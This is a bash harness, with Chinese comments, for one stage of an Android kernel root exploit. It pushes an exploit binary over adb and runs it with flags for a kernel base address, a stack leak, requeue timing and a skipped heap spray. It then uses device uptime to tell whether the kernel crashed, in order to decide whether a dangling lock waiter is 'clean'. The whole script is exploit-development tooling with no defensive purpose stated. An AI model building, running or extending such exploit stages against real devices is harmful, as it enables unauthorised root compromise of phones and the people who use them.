#!/bin/bash
# stage5：CLEAN1 时序 + 完全不喷涂（G12_SKIP_SPRAY）——判"干净悬垂"
#   ALIVE  ⇒ 悬垂干净，之前的崩确实来自喷涂（可放心换 pselect）
#   CRASH  ⇒ 悬垂是脏的（waiter 仍在真实锁树里），CLEAN1 时序本身不成立
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p28}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=3000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_SKIP_SPRAY=1 G12_T2_DELAY=8000 G12_TRIG_N=1 G12_PARK_FOREVER=1 G12_NO_EXIT=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 60); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 10; done; return 1; }
U0=$(wait_up) || { echo "no device"; exit 0; }
[ -f "$BIN" ] || { echo "BIN missing"; exit 1; }
timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
echo "md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
timeout 120 $ADB shell "cd /data/local/tmp && $ENVS timeout 40 ./glfZ root" 2>&1|grep -aE "stack leak|skip-spray|requeue|\[!\]" | head -6
U1=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
M=$(timeout 12 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
echo "[stage5] $V  U0=$U0 U1=$U1"
echo "  marks: ${M:0:400}"
